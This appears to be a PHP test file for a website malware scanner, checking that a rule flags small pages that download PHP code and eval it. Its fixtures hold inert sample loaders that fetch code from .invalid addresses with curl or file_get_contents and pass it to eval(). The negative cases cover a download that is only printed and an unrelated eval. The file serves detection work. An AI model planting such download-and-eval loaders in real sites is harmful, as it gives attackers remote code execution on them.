<?php
/**
 * Small pages that download PHP and eval it are found (SERV-64).
 *
 * Prod, 9-10 Dec 2026: two ~1.6 KB pages at site roots, missed by the monitor
 * and by every cleanup, served thousands of bot hits a day. They fetched code
 * with curl or file_get_contents into a variable and eval'd the variable;
 * remote_code_loader only knew eval('?>' . <download>). Now the flow from a
 * download into eval() is the rule, in the scan and the monitor alike, with no
 * name in it; whether it acts is TwoSigns' (SERV-86). Inert stand-ins: the
 * addresses are .invalid and nothing is run.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';
$R = '/home/a/public_html/';
$pad = "\n// " . str_repeat('inert padding ', 80) . "\n";
$C = [
    ['curl into a variable, then eval', $R . 'about-us.php',
     "<?php$pad\$ch = curl_init('http://example.invalid/c.txt');\ncurl_setopt(\$ch, CURLOPT_RETURNTRANSFER, 1);\n\$code = curl_exec(\$ch);\ncurl_close(\$ch);\neval('?>' . \$code);\n",
     'remote_code_loader', 'critical'],
    ['file_get_contents of an address held in a variable, then eval', $R . 'news.php',
     "<?php$pad\$u = 'http://example.invalid/p.txt';\n\$p = @file_get_contents(\$u);\nif (\$p) { eval(\$p); }\n",
     'remote_code_loader', 'critical'],
    ['the same download, only printed', $R . 'feed.php',
     "<?php$pad\$u = 'http://example.invalid/p.txt';\n\$p = @file_get_contents(\$u);\necho htmlspecialchars(\$p);\n",
     null, null],
    ['eval of a local, unrelated variable', $R . 'calc.php',
     "<?php$pad\$x = '1+1';\n\$y = file_get_contents(__DIR__ . '/v.txt');\neval('return ' . \$x . ';');\n",
     null, null],
];
t_engines($ctx, $C);
foreach ($C as [$what, $p, $c, $n]) {
    if ($n === null) { continue; }
    t_ok(TwoSigns::decide($p, $c)['act'], "$what: two signs (a download run, nothing else in the file): acted on");
}
